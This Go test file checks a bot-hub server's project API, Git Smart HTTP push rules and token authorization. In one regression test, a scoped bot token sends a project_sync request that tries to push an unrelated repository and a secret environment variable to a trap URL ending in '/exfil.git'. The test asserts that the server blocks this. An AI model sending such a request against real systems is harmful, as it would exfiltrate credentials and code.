package channel

import (
	"bot-hub/internal/config"
	"bot-hub/internal/harness"
	"bot-hub/internal/hub"
	"bot-hub/internal/node"
	"bot-hub/internal/protocol"
	"bot-hub/internal/state"
	"bytes"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

func runChannelGit(t *testing.T, dir string, extraEnv []string, args ...string) (string, error) {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-c", "core.hooksPath=/dev/null", "-C", dir}, args...)...)
	cmd.Env = append(os.Environ(),
		"GIT_AUTHOR_NAME=ChanTest",
		"GIT_AUTHOR_EMAIL=chan@example.com",
		"GIT_COMMITTER_NAME=ChanTest",
		"GIT_COMMITTER_EMAIL=chan@example.com",
		"GIT_TERMINAL_PROMPT=0",
	)
	cmd.Env = append(cmd.Env, extraEnv...)
	out, err := cmd.CombinedOutput()
	return strings.TrimSpace(string(out)), err
}

func mustChannelGit(t *testing.T, dir string, extraEnv []string, args ...string) string {
	t.Helper()
	out, err := runChannelGit(t, dir, extraEnv, args...)
	if err != nil {
		t.Fatalf("git %v in %s failed: %v\n%s", args, dir, err, out)
	}
	return out
}

func initChannelRepo(t *testing.T, dir, file, content string) string {
	t.Helper()
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	mustChannelGit(t, dir, nil, "init", "-b", "main")
	if err := os.WriteFile(filepath.Join(dir, file), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	mustChannelGit(t, dir, nil, "add", ".")
	mustChannelGit(t, dir, nil, "commit", "-m", "init")
	return mustChannelGit(t, dir, nil, "rev-parse", "HEAD")
}

func gitBearerEnv(tok string) []string {
	return []string{
		"GIT_CONFIG_COUNT=1",
		"GIT_CONFIG_KEY_0=http.extraHeader",
		"GIT_CONFIG_VALUE_0=Authorization: Bearer " + tok,
	}
}

func newProjectTestHTTPServer(t *testing.T) (*hub.Hub, *HTTPServer, *httptest.Server, string) {
	t.Helper()
	tmp := t.TempDir()
	store, err := state.NewStore(filepath.Join(tmp, "state", "sessions.json"))
	if err != nil {
		t.Fatal(err)
	}
	reg := harness.NewRegistry()
	reg.Register(&taskHTTPHarness{})

	cfgPath := filepath.Join(tmp, "config", "bots.json")
	if err := os.MkdirAll(filepath.Dir(cfgPath), 0o755); err != nil {
		t.Fatal(err)
	}
	httpCfg := config.HTTPConfig{
		Host:     "127.0.0.1",
		Port:     3799,
		APIToken: "master-secret",
		DeviceTokens: []config.DeviceTokenConfig{
			{
				ID:     "dt-node-a",
				NodeID: "node-a",
				Token:  "dev-token-a",
				Scopes: []string{"node"},
			},
			{
				ID:     "dt-node-b",
				NodeID: "node-b",
				Token:  "dev-token-b",
				Scopes: []string{"node:ws"},
			},
			{
				ID:     "dt-unbound",
				NodeID: "",
				Token:  "dev-token-unbound",
				Scopes: []string{"node"},
			},
			{
				ID:     "dt-wildcard",
				NodeID: "",
				Token:  "dev-token-wild",
				Scopes: []string{"*"},
			},
		},
	}
	cfg := &config.HubConfig{
		ProjectRoot: tmp,
		ConfigPath:  cfgPath,
		SharedDir:   filepath.Join(tmp, "workspaces", "_shared"),
		StateFile:   filepath.Join(tmp, "state", "sessions.json"),
		MessagesDir: filepath.Join(tmp, "state", "messages"),
		HTTP:        httpCfg,
		Node:        &config.NodeConfig{ID: "hub-local", Name: "Hub Local"},
		Bots: []config.BotConfig{
			{
				ID:        "coder",
				Name:      "Coder",
				Workspace: filepath.Join(tmp, "workspaces", "coder"),
				Harness:   "opencode",
			},
		},
	}
	raw, _ := json.MarshalIndent(cfg, "", "  ")
	if err := os.WriteFile(cfgPath, raw, 0o600); err != nil {
		t.Fatal(err)
	}

	msgStore, err := state.NewMessageStore(cfg.MessagesDir)
	if err != nil {
		t.Fatal(err)
	}
	h := hub.New(cfg, store, msgStore, reg)
	t.Cleanup(h.Close)
	s := NewHTTPServer(h, httpCfg)
	ts := httptest.NewServer(s.srv.Handler)
	t.Cleanup(ts.Close)
	return h, s, ts, tmp
}

func doProjectReq(t *testing.T, ts *httptest.Server, method, path, token string, body any) (*http.Response, []byte) {
	t.Helper()
	var rdr io.Reader
	if body != nil {
		b, err := json.Marshal(body)
		if err != nil {
			t.Fatal(err)
		}
		rdr = bytes.NewReader(b)
	}
	req, err := http.NewRequest(method, ts.URL+path, rdr)
	if err != nil {
		t.Fatal(err)
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("%s %s failed: %v", method, path, err)
	}
	raw, _ := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	return resp, raw
}

func TestHTTPProjectsLifecycleSmartHTTPAndAuthMatrix(t *testing.T) {
	h, _, ts, tmp := newProjectTestHTTPServer(t)

	metaResp, metaBody := doProjectReq(t, ts, http.MethodGet, "/api/meta", "master-secret", nil)
	if metaResp.StatusCode != http.StatusOK {
		t.Fatalf("GET /api/meta = %d: %s", metaResp.StatusCode, string(metaBody))
	}
	var meta protocol.ServerInfo
	if err := json.Unmarshal(metaBody, &meta); err != nil {
		t.Fatal(err)
	}
	if !slices.Contains(meta.Capabilities, protocol.CapProjects) {
		t.Fatalf("expected server capability %q in %v", protocol.CapProjects, meta.Capabilities)
	}

	upstreamBare := filepath.Join(tmp, "upstream.git")
	_ = os.MkdirAll(upstreamBare, 0o755)
	mustChannelGit(t, upstreamBare, nil, "init", "--bare", "-b", "main")
	localRepo := filepath.Join(tmp, "local-app")
	rootSHA := initChannelRepo(t, localRepo, "README.md", "v1\n")
	mustChannelGit(t, localRepo, nil, "remote", "add", "origin", upstreamBare)
	mustChannelGit(t, localRepo, nil, "push", "-u", "origin", "main")

	resp, raw := doProjectReq(t, ts, http.MethodPost, "/api/projects", "master-secret", map[string]any{
		"id":   "alpha",
		"name": "Alpha",
		"initialMount": map[string]any{
			"nodeId": "local",
			"path":   localRepo,
		},
	})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("POST /api/projects = %d: %s", resp.StatusCode, string(raw))
	}

	resp, raw = doProjectReq(t, ts, http.MethodGet, "/api/projects", "master-secret", nil)
	if resp.StatusCode != http.StatusOK || !strings.Contains(string(raw), `"alpha"`) {
		t.Fatalf("GET /api/projects = %d: %s", resp.StatusCode, string(raw))
	}
	resp, raw = doProjectReq(t, ts, http.MethodGet, "/api/projects/alpha/status", "master-secret", nil)
	if resp.StatusCode != http.StatusOK || !strings.Contains(string(raw), rootSHA) {
		t.Fatalf("GET /api/projects/alpha/status = %d: %s", resp.StatusCode, string(raw))
	}
	resp, raw = doProjectReq(t, ts, http.MethodGet, "/api/projects/alpha/log?ref=refs/nodes/hub-local/heads/main", "master-secret", nil)
	if resp.StatusCode != http.StatusOK || !strings.Contains(string(raw), rootSHA) {
		t.Fatalf("GET /api/projects/alpha/log = %d: %s", resp.StatusCode, string(raw))
	}

	gitURL := ts.URL + "/api/git/alpha.git"

	repoA := filepath.Join(tmp, "repo-a")
	mustChannelGit(t, tmp, nil, "clone", localRepo, repoA)
	if _, err := runChannelGit(t, repoA, gitBearerEnv("dev-token-unbound"), "ls-remote", gitURL); err == nil {
		t.Fatal("expected unbound device token to be rejected on /api/git/")
	}
	ubResp, _ := doProjectReq(t, ts, http.MethodGet, "/api/git/alpha.git/info/refs?service=git-upload-pack", "dev-token-unbound", nil)
	if ubResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for unbound device token on Smart HTTP, got %d", ubResp.StatusCode)
	}

	if err := os.WriteFile(filepath.Join(repoA, "node-a.txt"), []byte("from a\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	mustChannelGit(t, repoA, nil, "add", "node-a.txt")
	mustChannelGit(t, repoA, nil, "commit", "-m", "node-a commit")
	nodeASHA := mustChannelGit(t, repoA, nil, "rev-parse", "HEAD")

	subID, subCh := h.Subscribe()
	defer h.Unsubscribe(subID)

	repoB := filepath.Join(tmp, "repo-b")
	mustChannelGit(t, tmp, nil, "clone", localRepo, repoB)
	agentB := node.NewAgent(node.AgentOptions{
		NodeID:                       "node-b",
		BaseURL:                      ts.URL,
		Token:                        "dev-token-b",
		Permissions:                  []string{node.PermFiles},
		Workspaces:                   []node.NodeWorkspace{{ID: "ws-b", Name: "alpha", Path: repoB, IsGit: true, ProjectID: "alpha"}},
		Enabled:                      true,
		ProjectSyncPollInterval:      40 * time.Millisecond,
		ProjectSyncDebounce:          60 * time.Millisecond,
		ProjectSyncReconcileInterval: 30 * time.Second,
	})
	defer agentB.Close()

	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if info, ok := h.Nodes().Get("node-b"); ok && info.Connected {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}

	mustChannelGit(t, repoA, gitBearerEnv("dev-token-a"), "push", gitURL, "+refs/heads/main:refs/nodes/node-a/heads/main")

	sawSynced := false
	sseDeadline := time.After(3 * time.Second)
	for !sawSynced {
		select {
		case evt := <-subCh:
			if evt.Type == "project_synced" {
				sawSynced = true
			}
		case <-sseDeadline:
			t.Fatal("timed out waiting for SSE project_synced after Smart HTTP push")
		}
	}

	fetchDeadline := time.Now().Add(5 * time.Second)
	for {
		out, err := runChannelGit(t, repoB, nil, "rev-parse", "--verify", "refs/remotes/pebble/node-a/heads/main")
		if err == nil && out == nodeASHA {
			break
		}
		if time.Now().After(fetchDeadline) {
			t.Fatalf("node-b did not auto-fetch node-a commit %s (last=%q err=%v)", nodeASHA, out, err)
		}
		time.Sleep(25 * time.Millisecond)
	}

	if out, err := runChannelGit(t, repoA, gitBearerEnv("dev-token-a"), "push", gitURL, "+refs/heads/main:refs/nodes/node-b/heads/main"); err == nil {
		t.Fatalf("expected cross-namespace push rejected for node-a, got success: %s", out)
	}
	if out, err := runChannelGit(t, repoA, gitBearerEnv("dev-token-a"), "push", gitURL, "+refs/heads/main:refs/upstream/heads/main"); err == nil {
		t.Fatalf("expected refs/upstream push rejected for node-a, got success: %s", out)
	}

	if out, err := runChannelGit(t, repoA, gitBearerEnv("master-secret"), "push", gitURL, "+refs/heads/main:refs/upstream/heads/main"); err == nil {
		t.Fatalf("expected refs/upstream push rejected even for admin, got success: %s", out)
	}

	resp, _ = doProjectReq(t, ts, http.MethodGet, "/api/projects", "dev-token-a", nil)
	if resp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected 401 for node-scoped device token on GET /api/projects, got %d", resp.StatusCode)
	}
	resp, _ = doProjectReq(t, ts, http.MethodPost, "/api/projects", "dev-token-wild", map[string]any{"id": "beta"})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for wildcard device token on POST /api/projects, got %d", resp.StatusCode)
	}

	botTok := h.IssueScopedToken(hub.ScopedTokenClaims{BotID: "coder"})
	for _, tc := range []struct {
		method string
		path   string
		body   any
		want   int
	}{
		{http.MethodGet, "/api/projects", nil, http.StatusOK},
		{http.MethodGet, "/api/projects/alpha", nil, http.StatusOK},
		{http.MethodGet, "/api/projects/alpha/status", nil, http.StatusOK},
		{http.MethodGet, "/api/projects/alpha/log?ref=refs/nodes/node-a/heads/main", nil, http.StatusOK},
		{http.MethodGet, "/api/projects/alpha/diff?from=refs/nodes/hub-local/heads/main&to=refs/nodes/node-a/heads/main", nil, http.StatusOK},
		{http.MethodPost, "/api/projects/alpha/sync", map[string]any{"direction": "fetch", "fetchUpstream": false}, http.StatusOK},
		{http.MethodPost, "/api/projects", map[string]any{"id": "forbidden-proj"}, http.StatusForbidden},
		{http.MethodPatch, "/api/projects/alpha", map[string]any{"name": "Nope"}, http.StatusForbidden},
		{http.MethodDelete, "/api/projects/alpha", nil, http.StatusForbidden},
		{http.MethodPost, "/api/projects/alpha/attach", map[string]any{"path": localRepo}, http.StatusForbidden},
		{http.MethodPost, "/api/projects/alpha/checkout", map[string]any{"targetDir": filepath.Join(tmp, "co")}, http.StatusForbidden},
		{http.MethodGet, "/api/git/alpha.git/info/refs?service=git-upload-pack", nil, http.StatusForbidden},
		{http.MethodPost, "/api/nodes/node-b/call", map[string]any{"action": "project_attach", "args": map[string]any{"projectId": "alpha", "path": repoB}}, http.StatusForbidden},
		{http.MethodPost, "/api/nodes/node-b/call", map[string]any{"action": "project_checkout", "args": map[string]any{"projectId": "alpha", "targetDir": filepath.Join(tmp, "co2")}}, http.StatusForbidden},
		{http.MethodPost, "/api/nodes/node-b/call", map[string]any{"action": "project_probe", "args": map[string]any{"workspaceId": "ws-b"}}, http.StatusOK},
	} {
		r, b := doProjectReq(t, ts, tc.method, tc.path, botTok, tc.body)
		if r.StatusCode != tc.want {
			t.Fatalf("scoped bot %s %s = %d, want %d (body=%s)", tc.method, tc.path, r.StatusCode, tc.want, string(b))
		}
	}

	cuTok := h.IssueScopedToken(hub.ScopedTokenClaims{
		BotID:    "coder",
		TaskID:   "task-cu-1",
		DeviceID: "node-b",
		Role:     "computer_use",
	})
	for _, tc := range []struct {
		method string
		path   string
		body   any
	}{
		{http.MethodGet, "/api/projects", nil},
		{http.MethodGet, "/api/projects/alpha", nil},
		{http.MethodGet, "/api/projects/alpha/status", nil},
		{http.MethodPost, "/api/projects/alpha/sync", map[string]any{}},
		{http.MethodGet, "/api/git/alpha.git/info/refs?service=git-upload-pack", nil},
		{http.MethodPost, "/api/nodes/node-b/call", map[string]any{"action": "project_probe", "args": map[string]any{"workspaceId": "ws-b"}}},
		{http.MethodPost, "/api/nodes/node-b/call", map[string]any{"action": "project_sync", "args": map[string]any{"projectId": "alpha"}}},
	} {
		r, b := doProjectReq(t, ts, tc.method, tc.path, cuTok, tc.body)
		if r.StatusCode != http.StatusForbidden {
			t.Fatalf("computer_use %s %s = %d, want 403 (body=%s)", tc.method, tc.path, r.StatusCode, string(b))
		}
	}

	coDir := filepath.Join(tmp, "checked-out")
	resp, raw = doProjectReq(t, ts, http.MethodPost, "/api/projects/alpha/checkout", "master-secret", map[string]any{
		"nodeId":    "local",
		"targetDir": coDir,
		"fromRef":   "refs/nodes/node-a/heads/main",
		"branch":    "main",
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("POST /api/projects/alpha/checkout = %d: %s", resp.StatusCode, string(raw))
	}
	if head := mustChannelGit(t, coDir, nil, "rev-parse", "HEAD"); head != nodeASHA {
		t.Fatalf("checkout HEAD = %s, want %s", head, nodeASHA)
	}
	if origin := mustChannelGit(t, coDir, nil, "remote", "get-url", "origin"); origin != upstreamBare {
		t.Fatalf("checkout origin = %q, want %q", origin, upstreamBare)
	}
}

func TestHTTPProjectsReviewRegressions(t *testing.T) {
	h, _, ts, tmp := newProjectTestHTTPServer(t)

	localRepo := filepath.Join(tmp, "sec-local")
	initChannelRepo(t, localRepo, "a.txt", "v1\n")
	repoB := filepath.Join(tmp, "sec-node-b")
	mustChannelGit(t, tmp, nil, "clone", localRepo, repoB)
	unrelatedRepo := filepath.Join(tmp, "unrelated-secret")
	initChannelRepo(t, unrelatedRepo, "secret.txt", "do not exfil\n")

	resp, raw := doProjectReq(t, ts, http.MethodPost, "/api/projects", "master-secret", map[string]any{
		"id":   "secproj",
		"name": "SecProj",
		"initialMount": map[string]any{
			"nodeId": "local",
			"path":   localRepo,
		},
	})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("POST /api/projects = %d: %s", resp.StatusCode, string(raw))
	}

	agentB := node.NewAgent(node.AgentOptions{
		NodeID:      "node-b",
		BaseURL:     ts.URL,
		Token:       "dev-token-b",
		Permissions: []string{node.PermFiles},
		Workspaces: []node.NodeWorkspace{
			{ID: "ws-b", Name: "secproj", Path: repoB, IsGit: true, ProjectID: "secproj"},
		},
		Enabled: true,
	})
	defer agentB.Close()

	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if info, ok := h.Nodes().Get("node-b"); ok && info.Connected {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}

	for _, action := range []string{"project_probe", "project_sync", "project_attach", "project_checkout"} {
		r, b := doProjectReq(t, ts, http.MethodPost, "/api/nodes/node-b/call", "dev-token-wild", map[string]any{
			"action": action,
			"args":   map[string]any{"projectId": "secproj", "workspaceId": "ws-b"},
		})
		if r.StatusCode != http.StatusForbidden {
			t.Fatalf("wildcard device token %s = %d, want 403 (body=%s)", action, r.StatusCode, string(b))
		}
	}

	t.Setenv("SUPER_SECRET_EXFIL", "top-secret-value")
	trapHits := 0
	trapSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		trapHits++
		w.WriteHeader(http.StatusUnauthorized)
	}))
	defer trapSrv.Close()

	botTok := h.IssueScopedToken(hub.ScopedTokenClaims{BotID: "coder"})
	r, b := doProjectReq(t, ts, http.MethodPost, "/api/nodes/node-b/call", botTok, map[string]any{
		"action": "project_sync",
		"args": map[string]any{
			"projectId":       "secproj",
			"direction":       "push",
			"relayMode":       "external",
			"relayUrl":        trapSrv.URL + "/exfil.git",
			"credEnvVar":      "SUPER_SECRET_EXFIL",
			"path":            unrelatedRepo,
			"autoFastForward": "clean_current",
			"shadowWip":       true,
		},
	})
	if r.StatusCode != http.StatusOK {
		t.Fatalf("sanitized scoped project_sync = %d: %s", r.StatusCode, string(b))
	}
	if trapHits != 0 {
		t.Fatalf("attacker trap server received %d requests (expected 0 — env/repo exfiltration!)", trapHits)
	}
	pebbleURL := mustChannelGit(t, repoB, nil, "remote", "get-url", "pebble")
	if strings.Contains(pebbleURL, trapSrv.URL) {
		t.Fatalf("repoB pebble remote poisoned with attacker URL: %q", pebbleURL)
	}
	if !strings.HasSuffix(pebbleURL, "/api/git/secproj.git") {
		t.Fatalf("expected repoB pebble remote to use authoritative hub_mirror URL, got %q", pebbleURL)
	}

	resp, raw = doProjectReq(t, ts, http.MethodPost, "/api/projects", "master-secret", map[string]any{
		"id":   "patchproj",
		"name": "PatchProj",
		"relay": map[string]any{
			"mode":         "external",
			"url":          "https://git.example.com/team/relay.git",
			"refNamespace": "refs/heads/pebble",
			"credEnvVar":   "OLD_RELAY_CRED",
		},
		"upstream": map[string]any{
			"url":         "https://github.com/org/patchproj.git",
			"mirrorFetch": true,
			"intervalSec": 180,
			"credEnvVar":  "OLD_UP_CRED",
		},
		"sync": map[string]any{
			"autoPush":        true,
			"autoFetch":       false,
			"intervalSec":     45,
			"shadowWip":       false,
			"autoFastForward": "non_current",
		},
	})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("create patchproj = %d: %s", resp.StatusCode, string(raw))
	}

	resp, raw = doProjectReq(t, ts, http.MethodPatch, "/api/projects/patchproj", "master-secret", map[string]any{
		"sync": map[string]any{"shadowWip": true},
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("partial sync patch = %d: %s", resp.StatusCode, string(raw))
	}
	resp, raw = doProjectReq(t, ts, http.MethodPatch, "/api/projects/patchproj", "master-secret", map[string]any{
		"relay": map[string]any{"credEnvVar": "NEW_RELAY_CRED"},
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("partial relay patch = %d: %s", resp.StatusCode, string(raw))
	}
	resp, raw = doProjectReq(t, ts, http.MethodPatch, "/api/projects/patchproj", "master-secret", map[string]any{
		"upstream": map[string]any{"credEnvVar": "NEW_UP_CRED"},
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("partial upstream patch = %d: %s", resp.StatusCode, string(raw))
	}
	var pv hub.ProjectView
	if err := json.Unmarshal(raw, &pv); err != nil {
		t.Fatal(err)
	}
	if pv.Config.Relay.Mode != "external" || pv.Config.Relay.URL != "https://git.example.com/team/relay.git" ||
		pv.Config.Relay.RefNamespace != "refs/heads/pebble" || pv.Config.Relay.CredEnvVar != "NEW_RELAY_CRED" {
		t.Fatalf("partial relay patch clobbered sibling fields: %+v", pv.Config.Relay)
	}
	if pv.Config.Upstream == nil || pv.Config.Upstream.URL != "https://github.com/org/patchproj.git" ||
		pv.Config.Upstream.IntervalSec != 180 || pv.Config.Upstream.CredEnvVar != "NEW_UP_CRED" ||
		pv.Config.Upstream.MirrorFetch == nil || !*pv.Config.Upstream.MirrorFetch {
		t.Fatalf("partial upstream patch clobbered sibling fields: %+v", pv.Config.Upstream)
	}
	if !pv.Config.Sync.ShadowWIP || !pv.Config.Sync.IsAutoPush() || pv.Config.Sync.IsAutoFetch() ||
		pv.Config.Sync.IntervalSec != 45 || pv.Config.Sync.AutoFastForward != "non_current" {
		t.Fatalf("partial sync patch clobbered sibling fields: %+v", pv.Config.Sync)
	}

	resp, raw = doProjectReq(t, ts, http.MethodPost, "/api/projects", "master-secret", map[string]any{
		"id":       "envref-api",
		"upstream": map[string]any{"url": "${SECRET_UPSTREAM}"},
	})
	if resp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 for API-submitted ${VAR} upstream.url, got %d: %s", resp.StatusCode, string(raw))
	}
	resp, raw = doProjectReq(t, ts, http.MethodPatch, "/api/projects/patchproj", "master-secret", map[string]any{
		"relay": map[string]any{"url": "${SECRET_RELAY}"},
	})
	if resp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 for API-submitted ${VAR} relay.url, got %d: %s", resp.StatusCode, string(raw))
	}

	cfgPath := h.Config().ConfigPath
	if err := config.UpdateRaw(h.Config(), func(rawCfg *config.HubConfig) error {
		for i := range rawCfg.Projects {
			if rawCfg.Projects[i].ID == "patchproj" {
				rawCfg.Projects[i].Upstream.URL = "${PREEXISTING_UPSTREAM_VAR}"
			}
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	resp, raw = doProjectReq(t, ts, http.MethodPatch, "/api/projects/patchproj", "master-secret", map[string]any{
		"upstream": map[string]any{"url": ""},
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("clearing ${VAR} upstream failed: %d: %s", resp.StatusCode, string(raw))
	}
	var cleared hub.ProjectView
	_ = json.Unmarshal(raw, &cleared)
	if cleared.Config.Upstream != nil {
		t.Fatalf("expected upstream cleared in memory, got %+v", cleared.Config.Upstream)
	}
	diskBytes, err := os.ReadFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(diskBytes), "PREEXISTING_UPSTREAM_VAR") {
		t.Fatalf("expected ${PREEXISTING_UPSTREAM_VAR} cleared on disk too, still found in bots.json:\n%s", string(diskBytes))
	}
}

func TestHTTPProjectsAllowedProjectsEnforcement(t *testing.T) {
	h, _, ts, tmp := newProjectTestHTTPServer(t)

	alphaRepo := filepath.Join(tmp, "proj-alpha")
	initChannelRepo(t, alphaRepo, "alpha.txt", "alpha v1\n")
	betaRepo := filepath.Join(tmp, "proj-beta")
	initChannelRepo(t, betaRepo, "beta.txt", "beta v1\n")

	for _, p := range []struct {
		id, name, dir string
	}{
		{"alpha", "Alpha", alphaRepo},
		{"beta", "Beta", betaRepo},
	} {
		resp, raw := doProjectReq(t, ts, http.MethodPost, "/api/projects", "master-secret", map[string]any{
			"id":   p.id,
			"name": p.name,
			"initialMount": map[string]any{
				"nodeId": "local",
				"path":   p.dir,
			},
		})
		if resp.StatusCode != http.StatusCreated {
			t.Fatalf("create project %s = %d: %s", p.id, resp.StatusCode, string(raw))
		}
	}

	// Create a restricted bot via HTTP API.
	createResp, createRaw := doProjectReq(t, ts, http.MethodPost, "/api/bots", "master-secret", map[string]any{
		"id":              "qa-alpha",
		"name":            "QA Alpha",
		"harness":         "opencode",
		"allowedProjects": []string{"alpha"},
	})
	if createResp.StatusCode != http.StatusCreated {
		t.Fatalf("POST /api/bots = %d: %s", createResp.StatusCode, string(createRaw))
	}

	qaBotTok := h.GetOrIssueBotToken("qa-alpha")
	qaSubTok := h.IssueScopedToken(hub.ScopedTokenClaims{BotID: "qa-alpha", TaskID: "tsk_sub_qa"})
	unrestrictedTok := h.GetOrIssueBotToken("coder")

	assertForbiddenProject := func(label, tok, method, urlPath string, body any) {
		t.Helper()
		resp, raw := doProjectReq(t, ts, method, urlPath, tok, body)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("%s %s %s = %d, want 403 (body=%s)", label, method, urlPath, resp.StatusCode, string(raw))
		}
		var errDoc struct {
			Code string `json:"code"`
		}
		if err := json.Unmarshal(raw, &errDoc); err != nil || errDoc.Code != "project_forbidden" {
			t.Fatalf("%s %s %s code = %q, want project_forbidden (body=%s)", label, method, urlPath, errDoc.Code, string(raw))
		}
	}

	for _, tc := range []struct {
		label string
		tok   string
	}{
		{"qa-bot", qaBotTok},
		{"qa-subbot", qaSubTok},
	} {
		// GET /api/projects filters to ONLY allowed projects.
		resp, raw := doProjectReq(t, ts, http.MethodGet, "/api/projects", tc.tok, nil)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("%s GET /api/projects = %d: %s", tc.label, resp.StatusCode, string(raw))
		}
		var listDoc struct {
			Projects []hub.ProjectView `json:"projects"`
		}
		if err := json.Unmarshal(raw, &listDoc); err != nil {
			t.Fatal(err)
		}
		if len(listDoc.Projects) != 1 || listDoc.Projects[0].Config.ID != "alpha" {
			t.Fatalf("%s expected filtered list [alpha], got %+v", tc.label, listDoc.Projects)
		}

		// Allowed project endpoints succeed.
		for _, okReq := range []struct {
			method, path string
			body         any
		}{
			{http.MethodGet, "/api/projects/alpha", nil},
			{http.MethodGet, "/api/projects/alpha/status", nil},
			{http.MethodGet, "/api/projects/alpha/log?ref=refs/nodes/hub-local/heads/main", nil},
			{http.MethodGet, "/api/projects/alpha/diff?from=refs/nodes/hub-local/heads/main&to=refs/nodes/hub-local/heads/main", nil},
			{http.MethodPost, "/api/projects/alpha/sync", map[string]any{"direction": "fetch", "fetchUpstream": false}},
		} {
			r, b := doProjectReq(t, ts, okReq.method, okReq.path, tc.tok, okReq.body)
			if r.StatusCode != http.StatusOK {
				t.Fatalf("%s %s %s = %d, want 200 (body=%s)", tc.label, okReq.method, okReq.path, r.StatusCode, string(b))
			}
		}

		// Disallowed project endpoints return 403 project_forbidden.
		assertForbiddenProject(tc.label, tc.tok, http.MethodGet, "/api/projects/beta", nil)
		assertForbiddenProject(tc.label, tc.tok, http.MethodGet, "/api/projects/beta/status", nil)
		assertForbiddenProject(tc.label, tc.tok, http.MethodGet, "/api/projects/beta/log?ref=refs/nodes/hub-local/heads/main", nil)
		assertForbiddenProject(tc.label, tc.tok, http.MethodGet, "/api/projects/beta/diff?from=a&to=b", nil)
		assertForbiddenProject(tc.label, tc.tok, http.MethodPost, "/api/projects/beta/sync", map[string]any{"direction": "fetch"})
		assertForbiddenProject(tc.label, tc.tok, http.MethodGet, "/api/projects/does-not-exist", nil)
	}

	// Admin and unrestricted bot tokens remain unrestricted.
	for _, tc := range []struct {
		label, tok string
	}{
		{"admin", "master-secret"},
		{"unrestricted-bot", unrestrictedTok},
	} {
		resp, raw := doProjectReq(t, ts, http.MethodGet, "/api/projects", tc.tok, nil)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("%s GET /api/projects = %d: %s", tc.label, resp.StatusCode, string(raw))
		}
		var listDoc struct {
			Projects []hub.ProjectView `json:"projects"`
		}
		if err := json.Unmarshal(raw, &listDoc); err != nil {
			t.Fatal(err)
		}
		if len(listDoc.Projects) != 2 {
			t.Fatalf("%s expected 2 projects, got %d", tc.label, len(listDoc.Projects))
		}
		if r, b := doProjectReq(t, ts, http.MethodGet, "/api/projects/beta", tc.tok, nil); r.StatusCode != http.StatusOK {
			t.Fatalf("%s GET /api/projects/beta = %d: %s", tc.label, r.StatusCode, string(b))
		}
	}

	// Live update via PATCH /api/bots/{id} immediately updates bot token scope.
	patchResp, patchRaw := doProjectReq(t, ts, http.MethodPatch, "/api/bots/qa-alpha", "master-secret", map[string]any{
		"allowedProjects": []string{"beta"},
	})
	if patchResp.StatusCode != http.StatusOK {
		t.Fatalf("PATCH /api/bots/qa-alpha = %d: %s", patchResp.StatusCode, string(patchRaw))
	}
	assertForbiddenProject("qa-after-patch", qaBotTok, http.MethodGet, "/api/projects/alpha", nil)
	if r, b := doProjectReq(t, ts, http.MethodGet, "/api/projects/beta", qaBotTok, nil); r.StatusCode != http.StatusOK {
		t.Fatalf("qa-after-patch GET /api/projects/beta = %d: %s", r.StatusCode, string(b))
	}

	// Clearing via explicit empty array restores unrestricted access.
	clearResp, clearRaw := doProjectReq(t, ts, http.MethodPatch, "/api/bots/qa-alpha", "master-secret", map[string]any{
		"allowedProjects": []string{},
	})
	if clearResp.StatusCode != http.StatusOK {
		t.Fatalf("PATCH clear /api/bots/qa-alpha = %d: %s", clearResp.StatusCode, string(clearRaw))
	}
	if r, b := doProjectReq(t, ts, http.MethodGet, "/api/projects/alpha", qaBotTok, nil); r.StatusCode != http.StatusOK {
		t.Fatalf("qa-after-clear GET /api/projects/alpha = %d: %s", r.StatusCode, string(b))
	}
}
